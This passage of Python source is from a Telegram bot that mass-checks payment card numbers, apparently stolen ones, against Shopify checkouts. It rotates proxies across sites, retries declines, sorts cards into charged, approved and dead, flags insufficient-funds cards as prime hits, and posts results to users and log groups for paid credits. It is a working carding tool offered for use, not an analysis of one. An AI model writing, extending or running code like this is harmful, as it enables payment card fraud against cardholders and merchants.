                    if re.search(r'(?<![A-Z])' + re.escape(curr) + r'(?![A-Z])', price_str):
                        found_curr = curr
                if found_curr:
                    currency = found_curr
                    price = price_str.replace(found_curr, "").strip() or price_str
                    for c in currencies:
                        price = re.sub(r'(?<![A-Z])' + re.escape(c) + r'(?![A-Z])', '', price).strip()
                if price == "":
                    price = price_str

                return (success, api_response, site, gateway, price, currency, proxy_status, http_status)
            else:
                return (
                    False, f"API Error: HTTP {response.status}",
                    site, "Shopify Payments", "0.00", "USD", "Error", http_status
                )

    except asyncio.CancelledError:
        raise
    except aiohttp.ClientError as e:
        return (False, f"Connection Error: {str(e)}", site, "Shopify Payments", "0.00", "USD", "Error", None)
    except Exception as e:
        return (False, f"Error: {str(e)}", site, "Shopify Payments", "0.00", "USD", "Error", None)


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# RESULT FILE GENERATION
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

def generate_result_file(session: dict, result_type: str, user_obj, plan_name: str) -> Tuple[BytesIO, str, int]:
    cards_list = []

    if result_type == "charged":
        cards_list  = session.get('charged_cards', [])
        type_label  = "CHARGED"
        type_emoji  = "💎"
    elif result_type == "live":
        cards_list  = session.get('live_cards', [])
        type_label  = "APPROVED"
        type_emoji  = "✅"
    elif result_type == "dead":
        cards_list  = session.get('dead_cards', [])
        type_label  = "Dead"
        type_emoji  = "❌"
    else:
        cards_list = (
            session.get('charged_cards', []) +
            session.get('live_cards', []) +
            session.get('dead_cards', []) +
            session.get('error_cards', [])
        )
        type_label = "All"
        type_emoji = "📁"

    # Approved file: show INSUFFICIENT_FUNDS first, then all remaining responses.
    if result_type == "live":
        cards_list = sorted(
            cards_list,
            key=lambda c: 0 if "INSUFFICIENT_FUNDS" in str(c.get('response', '')).upper() else 1
        )

    total_count  = len(cards_list)
    user_display = get_user_display(user_obj, plan_name)

    lines = []
    lines.append(f"[*] Gate ➵ Shopify  | 0-5 USD")
    lines.append("━━━━━━━━━━━━━━━━━━━")
    lines.append(f"   [*] Result ➵ {type_label} {type_emoji}")
    lines.append(f"   [*] Total ➵ {total_count}")
    lines.append("━━━━━━━━━━━━━━━━━━━")

    if total_count == 0:
        lines.append("No cards found for this category")
    else:
        for card_data in cards_list:
            cc       = card_data.get('card', 'N/A')
            response = card_data.get('response', 'N/A')
            price    = card_data.get('price', 'N/A')
            currency = card_data.get('currency', 'USD')
            lines.append(f"{cc} | {response} | ({price} {currency})")

    content     = "\n".join(lines)
    file_buffer = BytesIO(content.encode('utf-8'))
    file_buffer.seek(0)

    timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
    type_map  = {"charged": "CHARGED", "live": "LIVE", "dead": "DEAD", "all": "ALL"}
    filename  = f"LANXOCHK_{type_map.get(result_type, 'ALL')}_{timestamp}.txt"

    return file_buffer, filename, total_count


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MESSAGE SENDING HELPERS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

async def send_hit_log_to_group(bot: Bot, response_msg, user_obj, plan_name, proxy_status_formatted, price, currency="USD", state="approved"):
    user_link       = protect(build_user_link(user_obj))
    gateway_display = html_escape(f"Shopify | {price} {currency}")
    safe_response   = html_escape(str(response_msg))
    safe_plan       = html_escape(str(plan_name))
    gif_url         = await get_anime_gif()

    caption = build_log_caption(
        state=state,
        gate=f"Shopify | {price} {currency}",
        raw=response_msg,
        user=f"{user_link} {plan_badge(safe_plan)}",
    )
    
    reply_markup = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="LANXO", url=BOT, style="primary",
        icon_custom_emoji_id="5445104308884370368")]
    ])

    # Send animation with gif to HIT_LOG_GROUP_ID
    try:
        await bot.send_animation(
            chat_id=HIT_LOG_GROUP_ID,
            animation=gif_url,
            caption=caption,
            parse_mode="HTML",
            reply_markup=reply_markup,
        )
    except Exception as e:
        logging.error(f"Error sending hit log animation: {e}")


async def send_approved_msg_to_user(
    bot: Bot, cc_formatted, response_msg, bin_data,
    proxy_status_formatted, api_price, user_obj, plan_name, currency="USD"
, time_take=0.0):
    """Send the approved hit to the user's DM (private chat)."""
    bin_scheme   = html_escape(_display(bin_data.get("scheme")))
    bin_bank     = html_escape(_display(bin_data.get("bank")))
    country_name = html_escape(_display(bin_data.get("country")))
    country_flag = _display(bin_data.get("country_emoji"), "")
    bin_country  = f"{country_flag} {country_name}".strip() if country_flag else country_name
    bin_type     = html_escape(_display(bin_data.get("type")))
    gateway_display = html_escape("Autoshop")
    safe_response   = html_escape(str(response_msg))
    safe_proxy      = html_escape(str(proxy_status_formatted))
    user_link       = build_user_link(user_obj)
    dev_link = dev_badge()
    user_display    = f"{user_link} {plan_badge(str(plan_name))}"

    final_status = (
        f'<b>APPROVED</b> '
        f'<tg-emoji emoji-id="{CUSTOM_APPROVED_EMOJI_ID}">✅</tg-emoji>'
    )

    caption = (
        f'<b><a href="https://t.me/btcbuoy">[*]</a> Status ➵ {final_status}</b>\n'
        f'<tg-emoji emoji-id="5920055227133725805">💳</tg-emoji>\n'
        f'⤷ <code>{html_escape(cc_formatted)}</code>\n'
        f"━━━━━━━━━━━\n"
        f'<b><a href="https://t.me/btcbuoy">[*]</a> Gate ➵ {gateway_display} {api_price} {html_escape(str(currency))}</b>\n'
        f'<b><a href="https://t.me/btcbuoy">[*]</a> Raw ➵ {safe_response}</b>\n'
        f"━━━━━━━━━━━\n"
        f"<b>Type ➵</b> <code>[ {bin_type} ]</code>\n"
        f"<b>Info ➵</b> <code>{bin_scheme} - {bin_bank} - {bin_country}</code>\n"
        f"━━━━━━━━━━━\n"
        f'<tg-emoji emoji-id="5440621591387980068">🔜</tg-emoji> <b>>= {float(time_take):.2f}s</b>\n'
        f'<tg-emoji emoji-id="6028240037366207289">👤</tg-emoji> <b>>= {user_display}</b>\n'
        f'<tg-emoji emoji-id="5429615084856969948">🏴‍☠️</tg-emoji> <b>>= {dev_link}</b>'
    )

    try:
        await bot.send_message(
            chat_id=user_obj.id,
            text=caption,
            parse_mode="HTML",
        )
    except (TelegramForbiddenError, TelegramBadRequest) as e:
        logging.warning(f"[MSH] Could not DM approved hit to user {user_obj.id}: {e}")
    except Exception as e:
        logging.error(f"Error sending approved message to DM: {e}")


async def send_charged_msg_to_user(
    bot: Bot, cc_formatted, response_msg, bin_data,
    proxy_status_formatted, api_price, user_obj, plan_name, currency="USD"
, time_take=0.0):
    """
    Send the charged hit to the user's DM (private chat) and auto-pin it.
    """
    bin_scheme   = html_escape(_display(bin_data.get("scheme")))
    bin_bank     = html_escape(_display(bin_data.get("bank")))
    country_name = html_escape(_display(bin_data.get("country")))
    country_flag = _display(bin_data.get("country_emoji"), "")
    bin_country  = f"{country_flag} {country_name}".strip() if country_flag else country_name
    bin_type     = html_escape(_display(bin_data.get("type")))
    gateway_display = html_escape("Autoshop")
    safe_response   = html_escape(str(response_msg))
    safe_proxy      = html_escape(str(proxy_status_formatted))
    gif_url         = await get_anime_gif()
    user_link       = build_user_link(user_obj)
    dev_link = dev_badge()
    user_display    = f"{user_link} {plan_badge(str(plan_name))}"

    final_status = (
        f'<b>CHARGED</b> '
        f'<tg-emoji emoji-id="{get_next_charged_emoji_id()}">💎</tg-emoji>'
    )

    caption = (
        f'<b><a href="https://t.me/btcbuoy">[*]</a> Status ➵ {final_status}</b>\n'
        f'<tg-emoji emoji-id="5920055227133725805">💳</tg-emoji>\n'
        f'⤷ <code>{html_escape(cc_formatted)}</code>\n'
        f"━━━━━━━━━━━\n"
        f'<b><a href="https://t.me/btcbuoy">[*]</a> Gate ➵ {gateway_display} {api_price} {html_escape(str(currency))}</b>\n'
        f'<b><a href="https://t.me/btcbuoy">[*]</a> Raw ➵ {safe_response}</b>\n'
        f"━━━━━━━━━━━\n"
        f"<b>Type ➵</b> <code>[ {bin_type} ]</code>\n"
        f"<b>Info ➵</b> <code>{bin_scheme} - {bin_bank} - {bin_country}</code>\n"
        f"━━━━━━━━━━━\n"
        f'<tg-emoji emoji-id="5440621591387980068">🔜</tg-emoji> <b>>= {float(time_take):.2f}s</b>\n'
        f'<tg-emoji emoji-id="6028240037366207289">👤</tg-emoji> <b>>= {user_display}</b>\n'
        f'<tg-emoji emoji-id="5429615084856969948">🏴‍☠️</tg-emoji> <b>>= {dev_link}</b>'
    )

    # Send to user's DM (text only, no animation)
    try:
        sent = await bot.send_message(
            chat_id=user_obj.id,
            text=caption,
            parse_mode="HTML",
        )
        try:
            await bot.pin_chat_message(chat_id=user_obj.id, message_id=sent.message_id)
        except Exception as pin_e:
            logging.warning(f"[MSH] Could not pin charged DM to user {user_obj.id}: {pin_e}")

    except (TelegramForbiddenError, TelegramBadRequest) as e:
        logging.warning(f"[MSH] Could not DM charged hit to user {user_obj.id}: {e}")
    except Exception as e:
        logging.error(f"Error sending charged DM: {e}")

    # Also send to the extra charged group log
    group_caption = caption.replace(user_link, protect(user_link))
    for group_id in CHARGED_LOG_GROUP_ID:
        try:
            await bot.send_animation(
                chat_id=group_id,
                animation=gif_url,
                caption=group_caption,
                parse_mode="HTML",
            )
        except Exception as e:
            logging.error(f"Error sending HIT to extra charged group {group_id}: {e}")


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# BUTTONS & PROGRESS MESSAGE
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

def get_result_buttons(session_id: str, is_running: bool = True) -> dict:
    session = MSH_SESSIONS.get(session_id, {})

    approved_count = session.get('approved', 0)
    dead_count     = session.get('dead', 0)
    charged_count  = session.get('charged', 0)
    checked_count  = session.get('checked', 0)

    buttons = []

    buttons.append([
        {
            "text":          f"Approved ({approved_count})",
            "callback_data": MshResultCallback(session_id=session_id, result_type="live").pack(),
            "style":         "success",
        },
        {
            "text":          f"Declined ({dead_count})",
            "callback_data": MshResultCallback(session_id=session_id, result_type="dead").pack(),
            "style":         "danger",
        }
    ])

    buttons.append([
        {
            "text":          f"Charged ({charged_count})",
            "callback_data": MshResultCallback(session_id=session_id, result_type="charged").pack(),
            "style":         "primary",
        },
        {
            "text":          f"Total ({checked_count})",
            "callback_data": MshResultCallback(session_id=session_id, result_type="all").pack(),
            "style":         "primary",
        }
    ])

    if is_running:
        buttons.append([
            {
                "text":          "Stop Session",
                "callback_data": MshStopCallback(session_id=session_id).pack(),
                "style":         "danger",
            }
        ])

    return {"inline_keyboard": buttons}


async def update_progress_message(bot: Bot, session_id):
    session = MSH_SESSIONS.get(session_id)
    if not session:
        return

    current_time = time.time()
    last_update  = session.get('last_update_time', 0)
    is_finished  = session['status'] == "<b>Summary</b>"  # Fixed: was "</>"
    is_stopped   = session['status'] == "<b>Stopped</b>"

    if not is_finished and not is_stopped and (current_time - last_update) < 1.0:
        return

    elapsed     = current_time - session['start_time']
    minutes     = int(elapsed // 60)
    seconds     = int(elapsed % 60)
    elapsed_str = f"{minutes}m {seconds}s" if minutes > 0 else f"{seconds}s"

    if session['status'] == "<b>Checking…</b>":
        status_icon = "<tg-emoji emoji-id=\"5258077393884562645\">⬜️</tg-emoji>"
    elif session['status'] == "<b>Stopped</b>":
        status_icon = "<tg-emoji emoji-id=\"5247149163132493357\">⛔️</tg-emoji>"
    else:
        status_icon = "<tg-emoji emoji-id=\"6253754970349243649\">✨</tg-emoji>"

    status_text = session['status']
    status_text = f"<b>{status_text}</b>"

    proxy_manager = session.get('proxy_manager')
    proxy_info    = ""
    if proxy_manager:
        stats      = proxy_manager.get_stats()
        proxy_info = f"\n<b>Proxies ➵</b> <code>{stats['active']}/{stats['total_proxies']} active</code>"

    text = (
        f"<a href='https://t.me/btcbuoy'>[*]</a> <b>Gate ➵</b> <b>Shopify | Mass</b>\n"
        f"━━━━━━━━━━━━━━\n"
        f"      <a href='https://t.me/btcbuoy'>[*]</a> <b>Status ➵</b> {status_text} {status_icon}\n"
        f"      <a href='https://t.me/btcbuoy'>[*]</a> <b>Session ID ➵</b> <code>{session_id}</code>\n"
        f"━━━━━━━━━━━━━━\n"
        f"<b>Checked ➵</b> <code>[{session['checked']}/{session['total']}]</code>\n"        
        f"♘ <b>Approved ➵</b> <b>{session['approved']} </b><tg-emoji emoji-id=\"{CUSTOM_APPROVED_EMOJI_ID}\">✅</tg-emoji>\n"
        f"♞ <b>Charged ➵</b> <b>{session['charged']} </b><tg-emoji emoji-id=\"5427168083074628963\">💎</tg-emoji>\n"
        f"<b>Declined ➵</b> <b>{session['dead']} </b><tg-emoji emoji-id=\"{CUSTOM_DECLINED_EMOJI_ID}\">❌</tg-emoji>\n"        
        f"<b>Error ➵</b> <b>{session['errors']} </b><tg-emoji emoji-id=\"6255910249362885846\">⚠️</tg-emoji> \n"
        f"<b>Elapsed ➵</b> <b>{elapsed_str}</b> <tg-emoji emoji-id=\"5258419835922030550\">🕔</tg-emoji> \n"
        f"<b>Dev ➵</b> <a href='https://t.me/btcbuoy'>STARKZ</a> <tg-emoji emoji-id=\"5260681660189408650\">🏆</tg-emoji>"
    )

    if session.get('last_text') == text:
        return

    if session_id not in SESSION_LOCKS:
        SESSION_LOCKS[session_id] = asyncio.Lock()

    async with SESSION_LOCKS[session_id]:
        if session.get('last_text') == text:
            return

        is_running   = session['status'] == "<b>Checking…</b>"
        reply_markup = get_result_buttons(session_id, is_running=is_running)

        try:
            await bot.edit_message_text(
                chat_id=session['chat_id'],
                message_id=session['msg_id'],
                text=text,
                parse_mode="HTML",
                reply_markup=reply_markup,
                disable_web_page_preview=True
            )
            session['last_text']        = text
            session['last_update_time'] = current_time
        except TelegramBadRequest as e:
            error_msg = str(e).lower()
            if "message is not modified" not in error_msg and "message to edit not found" not in error_msg:
                logging.error(f"Error updating progress: {e}")
        except Exception as e:
            logging.error(f"Error updating progress: {e}")


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# SINGLE CARD PROCESSING
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

async def process_single_card(session_id, cc_formatted, cc_num, user_id, bot, user_obj, plan_name):
    check_started = time.time()
    print(f"[MSH] process_single_card called for {cc_formatted[:6]}**** session={session_id}")
    session = MSH_SESSIONS.get(session_id)
    if not session:
        print(f"[MSH] process_single_card: Session {session_id} not found!")
        return

    if is_session_stopped(session_id):
        return

    is_group = session.get('is_group', False)

    sites_list = get_sites()
    if not sites_list:
        logging.error(f"[MSH] sites.txt is empty — no sites available for session {session_id}")
        session['errors'] += 1
        return

    proxy_manager = session.get('proxy_manager')
    if not proxy_manager:
        logging.error(f"[MSH] No proxy manager found for session {session_id}")
        session['errors'] += 1
        return

    DECLINED_RESPONSES = [
        'CARD_DECLINED', 'PROCESSING_ERROR', 'GENERIC_ERROR',
        'GENERIC_DECLINE', 'DO NOT HONOR', 'DO_NOT_HONOR',
        'UNKNOWN_ERROR', 'Processing Error',
        'PICK_UP_CARD', 'DECISION_RULE_BLOCK',
        'FRAUD_SUSPECTED',
        'INVALID_PURCHASE_TYPE', 'INVALID_PAYMENT_METHOD',
        'TEST_MODE_LIVE_CARD', 'AMOUNT_TOO_SMALL',
        'INCORRECT_NUMBER', 'EXPIRED_CARD', 'DS_REQUIRED', 'APPROVED',
        'PAYMENTS_CREDIT_CARD_BRAND_NOT_SUPPORTED',
    ]

    result_status         = "ERROR"
    response_msg          = "Unknown Error"
    api_price             = "0.00"
    api_currency          = "USD"
    proxy_status_formatted = "Unknown 🔴"
    bin_data              = {}
    used_proxy            = None

    MAX_RETRIES = 10
    attempt     = 0
    # Rate limiting: minimum delay between requests to avoid Telegram flood control
    MIN_REQUEST_DELAY = 0.5  # seconds
    last_request_time = 0.0

    parts = cc_formatted.split('|')
    cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
    if len(yy) == 2:
        yy = "20" + yy

    if is_session_stopped(session_id):
        return

    try:
        bin_data = await get_bin_info(cc_num[:6])
    except Exception:
        bin_data = {}

    if is_session_stopped(session_id):
        return

    while attempt < MAX_RETRIES:
        if is_session_stopped(session_id):
            return

        # Rate limiting to avoid Telegram flood control
        now = time.time()
        if last_request_time > 0:
            elapsed = now - last_request_time
            if elapsed < MIN_REQUEST_DELAY:
                await asyncio.sleep(MIN_REQUEST_DELAY - elapsed)
        last_request_time = time.time()

        attempt    += 1
        proxy_result = proxy_manager.get_next_proxy()

        if not proxy_result:
            logging.error(f"[MSH] No proxies available for session {session_id}")
            session['errors'] += 1
            return

        proxy, is_rotated = proxy_result
        used_proxy        = proxy

        if is_session_stopped(session_id):
            return

        site = random.choice(sites_list)

        if is_session_stopped(session_id):
            return

        try:
            api_base = API_URLS[(attempt - 1) % len(API_URLS)]
            success, message, url, gateway, price, currency, proxy_status_raw, http_status = \
                await process_card_api(cc=cc, mes=mm, ano=yy, cvv=cvv, site=site, proxy=proxy, api_base=api_base)

            if is_session_stopped(session_id):
                return

            proxy_status_formatted = "🟢" if "live" in str(proxy_status_raw).lower() else "🔴"
            api_price              = price
            api_currency           = currency

            proxy_manager.report_result(proxy, message, http_status)

            message_upper = message.upper()
            message_lower = message.lower()

            if any(k in message_upper for k in CHARGED_KEYWORDS):
                result_status = "CHARGED"
                response_msg  = message
                break

            elif any(appr in message_upper for appr in APPROVED_RESPONSES):
                result_status = "APPROVED"
                response_msg  = message
                break

            elif any(declined.upper() in message_upper for declined in DECLINED_RESPONSES):
                result_status = "DEAD"
                response_msg  = message
                break

            else:
                is_proxy_error = proxy_manager.is_real_proxy_error(message, http_status)

                if is_proxy_error:
                    if attempt == MAX_RETRIES:
                        result_status = "ERROR"
                        response_msg  = f"Proxy Error: {message}"
                        break
                    else:
                        await asyncio.sleep(0.5)
                        continue

                elif any(retry_err.lower() in message_lower for retry_err in RETRY_ERRORS):
                    if attempt < MAX_RETRIES:
                        logging.info(
                            f"[MSH] Site/Step error ({message[:60]}...) — "
                            f"retrying with different site... ({attempt}/{MAX_RETRIES})"
                        )
                        await asyncio.sleep(0.3)
                        continue
                    else:
                        result_status = "ERROR"
                        response_msg  = f"Site Error (retried {MAX_RETRIES}x): {message}"
                        break

                else:
                    result_status = "ERROR"
                    response_msg  = message
                    break

        except asyncio.CancelledError:
            raise
        except Exception as e:
            if is_session_stopped(session_id):
                return
            proxy_manager.report_result(proxy, str(e), None)

            if attempt == MAX_RETRIES:
                result_status          = "ERROR"
                response_msg           = "Connection Error"
                proxy_status_formatted = "Error 🔴"
                break
            else:
                await asyncio.sleep(0.5)
                continue

    if is_session_stopped(session_id):
        return

    proxy_display = mask_proxy(used_proxy) if used_proxy else 'None'
    print(f"{cc_formatted} | {result_status} | {response_msg} | Proxy: {proxy_display}")
    logging.info(f"[MSH] {cc_formatted} | {result_status} | {response_msg} | Proxy: {proxy_display}")

    session['checked'] += 1

    elapsed = time.time() - check_started
    card_result_data = {
        'time_take': elapsed,
        'card':       cc_formatted,
        'response':   response_msg,
        'status':     result_status,
        'bin_info':   bin_data,
        'price':      api_price,
        'currency':   api_currency,
        'gateway':    'Shopify',
        'timestamp':  datetime.now().isoformat(),
        'proxy_used': proxy_display
    }

    if is_session_stopped(session_id):
        return

    if result_status == "CHARGED":
        session['charged'] += 1
        session['charged_cards'].append(card_result_data)

        await asyncio.gather(
            asyncio.to_thread(update_user_stats, user_id, True),
            asyncio.to_thread(increment_lifetime_stats, user_id, 1, 0, 0),
            asyncio.to_thread(log_hit_to_mshh, user_id, user_obj.username, user_obj.first_name),
            asyncio.to_thread(deduct_credits_atomic, user_id, 2),
        )

        if is_session_stopped(session_id):
            return

        await asyncio.gather(
            send_hit_log_to_group(bot, response_msg, user_obj, plan_name, proxy_status_formatted, api_price, api_currency, state="charged"),
            send_charged_msg_to_user(
                bot, cc_formatted, response_msg, bin_data,
                proxy_status_formatted, api_price, user_obj, plan_name, api_currency, elapsed
            ),
        )

    elif result_status == "APPROVED":
        session['approved'] += 1
        session['live_cards'].append(card_result_data)

        await asyncio.gather(
            asyncio.to_thread(update_user_stats, user_id, True),
            asyncio.to_thread(increment_lifetime_stats, user_id, 0, 1, 0),
            asyncio.to_thread(deduct_credits_atomic, user_id, 1),
        )

        if "INSUFFICIENT_FUNDS" in response_msg.upper():
            await asyncio.gather(
                send_hit_log_to_group(bot, response_msg, user_obj, plan_name, proxy_status_formatted, api_price, api_currency, state="approved"),
                send_approved_msg_to_user(
                    bot, cc_formatted, response_msg, bin_data,
                    proxy_status_formatted, api_price, user_obj, plan_name, api_currency, elapsed
                ),
            )

    elif result_status == "DEAD":
        session['dead'] += 1
        session['dead_cards'].append(card_result_data)

        await asyncio.gather(
            asyncio.to_thread(update_user_stats, user_id, False),
            asyncio.to_thread(increment_lifetime_stats, user_id, 0, 0, 1),
            asyncio.to_thread(deduct_credits_atomic, user_id, 1),
        )

    elif result_status == "ERROR":
        session['errors'] += 1
        session['error_cards'].append(card_result_data)
        await asyncio.gather(
            asyncio.to_thread(update_user_stats, user_id, False),
            asyncio.to_thread(increment_lifetime_stats, user_id, 0, 0, 1),
        )

    if is_session_stopped(session_id):
        return

    if session['checked'] % 25 == 0 or session['checked'] == session['total']:
        await update_progress_message(bot, session_id)


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# CALLBACK HANDLERS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

@router.callback_query(MshResultCallback.filter())
async def handle_result_callback(callback: types.CallbackQuery, callback_data: MshResultCallback):
    print(f"[MSH] RESULT CALLBACK for session {callback_data.session_id}, type={callback_data.result_type} by user {callback.from_user.id}")
    try:
        session_id  = callback_data.session_id
        result_type = callback_data.result_type

        session = MSH_SESSIONS.get(session_id)

        if not session:
            logging.warning(f"[MSH] Session not found for result callback: {session_id}. Active sessions: {len(MSH_SESSIONS)}")
            await callback.answer("Session expired or not found", show_alert=True)
            return

        if callback.from_user.id != session.get('user_id'):
            await callback.answer("No permission", show_alert=True)
            return

        if is_buttons_locked(session_id):
            remaining = get_remaining_lock(session_id)
            await callback.answer(f"Please wait {remaining} seconds before using buttons", show_alert=True)
            return

        if result_type == "charged":
            count = len(session.get('charged_cards', []))
        elif result_type == "live":
            count = len(session.get('live_cards', []))
        elif result_type == "dead":
            count = len(session.get('dead_cards', []))
        else:
            count = (
                len(session.get('charged_cards', [])) +
                len(session.get('live_cards', [])) +
                len(session.get('dead_cards', [])) +
                len(session.get('error_cards', []))
            )

        if count == 0:
            type_names = {"charged": "Charged", "live": "Live", "dead": "Dead", "all": ""}
            type_name  = type_names.get(result_type, "")
            await callback.answer(f"No {type_name} cards found", show_alert=True)
            return

        await callback.answer("Generating report...", show_alert=False)

        user_obj    = session.get('user_obj')
        plan_name   = session.get('plan_name', 'TRIAL')
        user_msg_id = session.get('user_msg_id')

        file_buffer, filename, total_count = generate_result_file(session, result_type, user_obj, plan_name)

        file_content = file_buffer.read()
        file_buffer.seek(0)

        type_emojis = {"charged": "💎", "live": "✅", "dead": "❌", "all": "📁"}
        type_labels = {"charged": "CHARGED", "live": "APPROVED", "dead": "DECLINED", "all": "ALL"}

        emoji = type_emojis.get(result_type, "📁")
        label = type_labels.get(result_type, "ALL")

        caption = (
            f"<b>Result Type ➵ {label} {emoji}</b>\n"
            f"<b>Total Cards ➵ {total_count}</b>\n"
            f"<b>Gate ➵ Shopify | Mass</b>"
        )

        document = types.BufferedInputFile(file=file_content, filename=filename)

        try:
            await callback.bot.send_document(
                chat_id=callback.message.chat.id,
                document=document,
                caption=caption,
                parse_mode="HTML",
                reply_to_message_id=user_msg_id
            )
        except TelegramBadRequest as e:
            err_lower = str(e).lower()
            if "message to reply not found" in err_lower or "reply message not found" in err_lower:
                try:
                    document = types.BufferedInputFile(file=file_content, filename=filename)
                except Exception:
                    document = types.BufferedInputFile(file=file_content, filename=filename)
                await callback.message.answer_document(document=document, caption=caption, parse_mode="HTML")
            else:
                raise

    except Exception as e:
        logging.error(f"Error handling result callback: {e}", exc_info=True)
        try:
            await callback.message.answer(f"Error: <code>{str(e)[:50]}</code>", parse_mode="HTML")
        except Exception:
            pass


@router.callback_query(MshStopCallback.filter())
async def handle_stop_callback(callback: types.CallbackQuery, callback_data: MshStopCallback):
    print(f"[MSH] STOP CALLBACK TRIGGERED for session {callback_data.session_id} by user {callback.from_user.id}")
    try:
        session_id = callback_data.session_id

        session = MSH_SESSIONS.get(session_id)

        if not session:
            logging.warning(f"[MSH] Session not found for stop callback: {session_id}. Active sessions: {len(MSH_SESSIONS)}")
            await callback.answer("Session expired or not found", show_alert=True)
            return

        if callback.from_user.id != session.get('user_id'):
            await callback.answer("No permission", show_alert=True)
            return

        if is_buttons_locked(session_id):
            remaining = get_remaining_lock(session_id)
            await callback.answer(f"Please wait {remaining} seconds before using buttons", show_alert=True)
            return

        if session['status'] != "<b>Checking…</b>":
            await callback.answer("Not running", show_alert=True)
            return

        session['status'] = "<b>Stopped</b>"

        print("[MSH] Stop signal sent")
        logging.info("[MSH] Stop signal sent")

        cancelled_count = 0
        for task in session.get('tasks', []):
            if not task.done():
                task.cancel()
                cancelled_count += 1

        await callback.answer("Stopping...", show_alert=False)

        print(f"[MSH] Cancelled {cancelled_count} tasks")
        logging.info(f"[MSH] Cancelled {cancelled_count} tasks")

        proxy_manager = session.get('proxy_manager')
        if proxy_manager:
            stats = proxy_manager.get_stats()
            print(
                f"[ProxyManager Stats] Total: {stats['total_proxies']}, "
                f"Active: {stats['active']}, Failed: {stats['failed']}, "
                f"Uses: {stats['total_uses']}"
            )
            logging.info(f"[ProxyManager Stats] {stats}")

        session['last_text'] = ""
        await update_progress_message(callback.bot, session_id)

    except Exception as e:
        logging.error(f"Error handling stop callback: {e}", exc_info=True)
        try:
            await callback.answer("Error stopping", show_alert=True)
        except Exception:
            pass


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MAIN COMMAND
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

@router.message(F.text.startswith("/msh") | F.caption.startswith("/msh"))
async def msh_command(message: types.Message):
    if not await asyncio.to_thread(is_gate_enabled, "msh"):
        await message.reply("Mass Gate under Maintenance.", parse_mode="HTML")
        return

    user    = message.from_user
    user_id = user.id
    bot     = message.bot

    is_premium, _ = get_premium_status(user_id)
    if not is_premium:
        await message.reply(
            "Please Upgrade Your Plan To Use This Feature.\n\nUse /plan To Upgrade.",
            parse_mode="HTML"
        )
        return

    is_checking = False
    for session_id, session_data in list(MSH_SESSIONS.items()):
        if session_data.get('user_id') == user_id and session_data.get('status') == "<b>Checking…</b>":
            is_checking = True
            break

    if is_checking:
        await message.reply(
            "Active Session\n\n"
            "You have a check running.\n"
            "Use the Stop button to stop it.",
            parse_mode="HTML"
        )
        return

    user_proxies = global_proxy_manager.get_all_proxies()
    if not user_proxies:
        await message.reply(
            "No Global Proxies!\n\n"
            "The bot owner has not loaded any proxies yet. Please try again later.",
            parse_mode="HTML"
        )
        return

    # Collect raw text from command, reply, caption, and/or attached file
    raw_text = ""

    cmd_text = message.text or message.caption or ""
    parts    = cmd_text.split(maxsplit=1)
    if len(parts) > 1:
        raw_text += parts[1] + " "

    if message.reply_to_message:
        replied_msg = message.reply_to_message
        if replied_msg.text:
            raw_text += replied_msg.text + " "
        elif replied_msg.caption:
            raw_text += replied_msg.caption + " "

    document = message.document
    if not document and message.reply_to_message:
        document = message.reply_to_message.document

    if document:
        if document.file_size > 5 * 1024 * 1024:
            await message.reply("File too large. Max 5MB.")
            return
        try:
            file_info    = await bot.get_file(document.file_id)
            byte_content = await bot.download_file(file_info.file_path)
            if byte_content:
                data      = byte_content.read() if hasattr(byte_content, 'read') else byte_content
                raw_text += data.decode('utf-8', errors='ignore')
        except Exception as e:
            await message.reply(f"Error reading file: {e}")
            return

    if not raw_text.strip():
        await message.reply(
            "No cards found.\n\n"
            "• /msh cc|mm|yy|cvv\n"
            "• Reply to cards with /msh\n"
            "• Send .txt file with /msh",
            parse_mode="HTML"
        )
        return

    # Extract & validate cards so we can check credits upfront
    extracted_cards = extract_cards_from_text(raw_text)
    if not extracted_cards:
        await message.reply("No valid card formats found.")
        return

    valid_cards         = []
    expired_count       = 0
    invalid_luhn_count  = 0
    MAX_VALID_CARDS     = 2000

    for card_string in extracted_cards:
        if len(valid_cards) >= MAX_VALID_CARDS:
            break
        parts_c = card_string.split('|')
        if len(parts_c) != 4:
            continue
        cc, mm, yy, cvv = parts_c
        if not luhn_check(cc):
            invalid_luhn_count += 1
            continue
        if is_expired(mm, yy):
            expired_count += 1
            continue
        valid_cards.append((card_string, cc))

    total_cards = len(valid_cards)
    if total_cards == 0:
        filter_info = ""
        if expired_count > 0 or invalid_luhn_count > 0:
            filter_info = f"Filtered {invalid_luhn_count} invalid & {expired_count} expired.\n"
        await message.reply(f"{filter_info}No valid cards to check.", parse_mode="HTML")
        return

    # Credit check: user must have at least 1 credit per card
    current_credits = await asyncio.to_thread(get_user_credits, user_id)
    if not is_owner_user(user_id) and current_credits < total_cards:
        await message.reply(
            f"Insufficient Credits\n\n"
            f"You need {total_cards} credits to check {total_cards} cards.\n"
            f"Your balance: {current_credits} credits.\n\n"
            f"Please add more credits or reduce the number of cards.",
            parse_mode="HTML"
        )
        return

    is_group = message.chat.type in ("group", "supergroup", "channel")

    asyncio.create_task(
        process_mass_check_background(message, bot, valid_cards, user, user_proxies, is_group, document)
    )


# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# BACKGROUND PROCESSING
